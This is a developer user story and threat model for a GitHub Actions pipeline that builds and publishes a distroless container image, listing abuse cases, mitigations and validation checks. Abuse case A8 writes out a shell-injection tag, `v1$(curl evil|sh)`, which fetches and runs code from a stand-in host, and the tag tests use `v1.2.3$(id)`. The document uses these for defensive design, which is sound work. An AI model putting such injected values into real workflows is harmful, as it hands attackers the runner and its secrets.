# Container Image

## User Story
As a developer I want a minimalistic container image to be built with GitHub Actions.
- On a merge into main a release candidate build should be built.
- On a pushed tag a container image with the same tag should be published, and an image with the tag "latest" published.

### Decisions
Design in [release.md](../design/release.md); the image itself in
[deployment.md](../design/deployment.md) "Image". Owner decisions:

- Published to both GitHub Container Registry (`ghcr.io`) and Docker Hub.
- The release candidate from main is published too (tags `main` and
  `main-<short sha>`), never as `latest`.
- Minimal means distroless: no shell and no package manager in the image. The
  `sh` wrapper that built `DATABASE_URL` is replaced by the app itself.
- One architecture: `linux/amd64`.
- The code checks and the tests run on GitHub, for pull requests too; an image is
  only published when they pass.

## Abuse Cases

Rating: Impact / Likelihood (L/M/H). Ordered by risk.

### PB001-A1 Compromised third-party action
- **Actor:** Supply-chain attacker who takes over an action's repository or moves its tag.
- **Target asset:** The registry credentials and the published image, and so every instance that pulls it.
- **Goal:** Run their code in the workflow, steal the Docker Hub token or the `GITHUB_TOKEN`, or push a backdoored image.
- **Abuse path:** 1) The workflow uses `some/action@v3`. 2) The attacker moves `v3` to a malicious commit. 3) The next run executes it with the secrets in the environment.
- **Impact:** H. **Likelihood:** M.

### PB001-A2 Untrusted code publishes an image
- **Actor:** Anyone who can open a pull request, or a contributor with limited rights.
- **Target asset:** The `latest` and release tags, and the registry secrets.
- **Goal:** Get their code into a published image without review.
- **Abuse path:** 1) Open a pull request that changes the workflow or the `Containerfile`. 2) A trigger such as `pull_request_target`, or a workflow that pushes on any branch or any tag, runs it with secrets. 3) Or push a tag on an unreviewed commit.
- **Impact:** H. **Likelihood:** M.

### PB001-A3 Leaked or over-powered registry credentials
- **Actor:** Anyone who reads the workflow logs, or an attacker from A1.
- **Target asset:** The Docker Hub account and the GHCR package.
- **Goal:** Push or delete images later, outside the workflow.
- **Abuse path:** 1) The token is echoed in a log, written to a file in the image or the cache, or is a full account password. 2) The workflow's `GITHUB_TOKEN` has write rights it does not need (contents, actions). 3) The attacker reuses it.
- **Impact:** H. **Likelihood:** L.

### PB001-A4 Broken or unsafe image published as `latest`
- **Actor:** The developer by mistake (a bad merge, a rebuilt base image).
- **Target asset:** The self-hosters' instances and data.
- **Goal:** (Accidental) ship an image that does not start, runs as root, contains secrets or sources, or has a shell again.
- **Abuse path:** 1) A change breaks the image. 2) The workflow pushes without testing it. 3) A self-hoster on `latest` pulls it and their instance breaks or gets weaker.
- **Impact:** H. **Likelihood:** M.

### PB001-A5 Tag confusion: a release tag points at other code
- **Actor:** The developer by mistake, or an attacker with push rights.
- **Target asset:** What a self-hoster believes they run.
- **Goal:** A tag such as `v1.2.0` or `latest` that does not match the reviewed source, or that moves later.
- **Abuse path:** 1) A git tag is deleted and pushed again on another commit, and the image tag is overwritten. 2) A pre-release tag becomes `latest`. 3) An older run finishes after a newer one and overwrites `main` or `latest` with older code.
- **Impact:** M. **Likelihood:** M.

### PB001-A6 Secrets or build context baked into the image
- **Actor:** Anyone who pulls the public image.
- **Target asset:** Tokens, `.env`, sources and git history.
- **Goal:** Read secrets from image layers.
- **Abuse path:** 1) The build context includes `.env` or `.git`, or a token is passed as a build argument. 2) The layer or the image history keeps it. 3) The image is public.
- **Impact:** H. **Likelihood:** L.

### PB001-A7 Unverifiable image origin
- **Actor:** Attacker who gets an image into a self-hoster's path (a look-alike Docker Hub name, a mirror, a moved tag).
- **Target asset:** The self-hoster's trust in the image.
- **Goal:** Make a foreign image pass as the official one.
- **Abuse path:** 1) Publish `bocka` under a similar name, or swap a tag. 2) The self-hoster has no way to check where an image was built.
- **Impact:** M. **Likelihood:** L.

### PB001-A8 Hostile input in the workflow
- **Actor:** Anyone who can name a branch or a tag, or write a commit message.
- **Target asset:** The workflow runner and its secrets.
- **Goal:** Shell injection through `${{ github.ref_name }}`, a commit message or a pull-request title in a `run:` step.
- **Abuse path:** 1) Push a tag named `` v1$(curl evil|sh) ``. 2) A `run:` step pastes it into the script. 3) The command runs with the secrets.
- **Impact:** H. **Likelihood:** L.

## Mitigations

| Abuse case | Preventive | Detective |
|---|---|---|
| A1 | Every action is pinned to a full 40-character commit SHA, with the version in a comment. Only well-known actions (GitHub's own `actions/*` and the registry logins). Secrets are only passed to the steps that need them. | The workflow check fails on any `uses:` that is not pinned to a SHA. Dependabot (`github-actions` ecosystem) proposes updates as reviewable pull requests. |
| A2 | The release workflow's triggers are `push` to `main` and `push` of tags matching `v*` only. Pull requests run `checks.yml` only, which has no secrets, no environment and a read-only token, and whose output never reaches an image. No `pull_request_target` and no `workflow_run`. Docker Hub secrets live in a GitHub environment (`release`) that only `main` and `v*` tags may use. The README tells the owner to protect `main` and `v*` tags with a ruleset. | The workflow check fails on any other trigger. Every published image carries the commit SHA as a label and a provenance attestation that names the workflow and the ref. |
| A3 | Docker Hub: a personal access token with the Read & Write scope (no delete), never the password, stored as an environment secret. GHCR: the run's own `GITHUB_TOKEN`. Top-level `permissions: contents: read`; only the publish job gets `packages: write`, `id-token: write` and `attestations: write`. Logins are `podman login --password-stdin` with the secret from the step's `env:`, never a command-line argument. | GitHub masks secrets in logs. The workflow check fails if `permissions` is missing or grants `write-all`, or if a secret appears in a `run:` line. |
| A4 | The formatting, clippy and test jobs (`checks.yml`) must pass before the image job starts. The workflow builds the image once and runs `scripts/smoke-deploy.sh --skip-build` on that exact image (non-root, no shell, no `.env`, no sources, `/healthz`, setup redirect, data survives a restart, `reset-password`) before anything is pushed. A failed check stops the run. | The run is red and nothing is pushed. The smoke test prints PASS/FAIL per check. |
| A5 | Version tags must match `vMAJOR.MINOR.PATCH` with an optional pre-release (`-rc.1`); others fail the run. Only a release tag without a pre-release part also gets `latest`. `concurrency` per ref, so runs of the same ref publish in order. The README asks the owner to block tag deletion and moves in a ruleset. | Image labels (`org.opencontainers.image.revision`, `version`) and the attestation show the commit; `podman inspect` or `gh attestation verify` compares it. |
| A6 | `.containerignore` / `.dockerignore` keep `.env`, `.git`, `target/` out of the context. No secret is ever a build argument; registry logins happen after the build. Multi-stage: only the binary and the site reach the final stage. | The smoke test checks for `.env`, sources, toolchain and secrets in the image history. |
| A7 | One official name per registry (`ghcr.io/<owner>/bocka`, `docker.io/<namespace>/bocka`) listed in the README. Build provenance attestation (`actions/attest-build-provenance`) on the pushed digest. | Self-hosters can run `gh attestation verify oci://… --owner <owner>`; the README shows how. |
| A8 | Untrusted values (`github.ref_name`, `github.sha`) reach `run:` steps only as environment variables (`env:`), quoted in the script, never as `${{ }}` inside the script. The tag is checked against the version pattern before use. | The workflow check fails on `${{` inside a `run:` block. |

### Validation checks (tests)
- Workflow (static check, `scripts/check-workflow.sh`):
  - triggers are exactly push to `main` and push of `v*` tags; no `pull_request_target`, `workflow_run` or `pull_request` with secrets;
  - `checks.yml` runs on `pull_request` and `workflow_call` only, has no secret, no environment and no write permission, and runs fmt, both clippy commands, the build and the tests, none of them allowed to fail;
  - the publish job needs the `checks` job, which calls `./.github/workflows/checks.yml` without secrets, and has no `if:` that runs it after a failure;
  - every `uses:` is pinned to a 40-character SHA (except the repository's own `checks.yml`, which comes from the same commit);
  - top-level `permissions` is `contents: read`; write permissions only on the publish job;
  - no `${{ … }}` expression inside a `run:` script;
  - the smoke test step runs before any push step, in the same job, on the same image;
  - `latest` is only pushed for a tag without a pre-release part; main gets `main` and `main-<sha>` only;
  - the Docker Hub token is only used by the login step and the job uses the `release` environment;
  - `actionlint` passes (run through its container image when not installed).
- Tag logic (`scripts/image-tags.sh`, used by the workflow): for `refs/heads/main` it prints `main` and `main-<7 hex>`; for `v1.2.3` it prints `v1.2.3` and `latest`; for `v1.2.3-rc.1` it prints only `v1.2.3-rc.1`; for `v1.2`, `1.2.3`, `latest`, `v1.2.3$(id)` or a branch other than main it fails without output.
- Image (smoke test, adapted for distroless): non-root (UID 10001); no `/bin/sh` or other shell, no package manager; no `.env`, sources or toolchain; OCI labels `source`, `revision` and `version` are set; `/healthz`, setup redirect, restart and `reset-password` still pass in compose and kube.
- Configuration (`src/config.rs` unit tests): `DATABASE_URL` wins when set; without it the URL is built from `POSTGRES_USER`, `POSTGRES_PASSWORD`, `POSTGRES_DB` with host `127.0.0.1:5432`; any of them missing is `Missing(..)`; special characters are percent-encoded; the `change-me` placeholder is still refused; `Debug` hides the built URL.

### Assumptions / known gaps

See [known-gaps.md](../known-gaps.md).
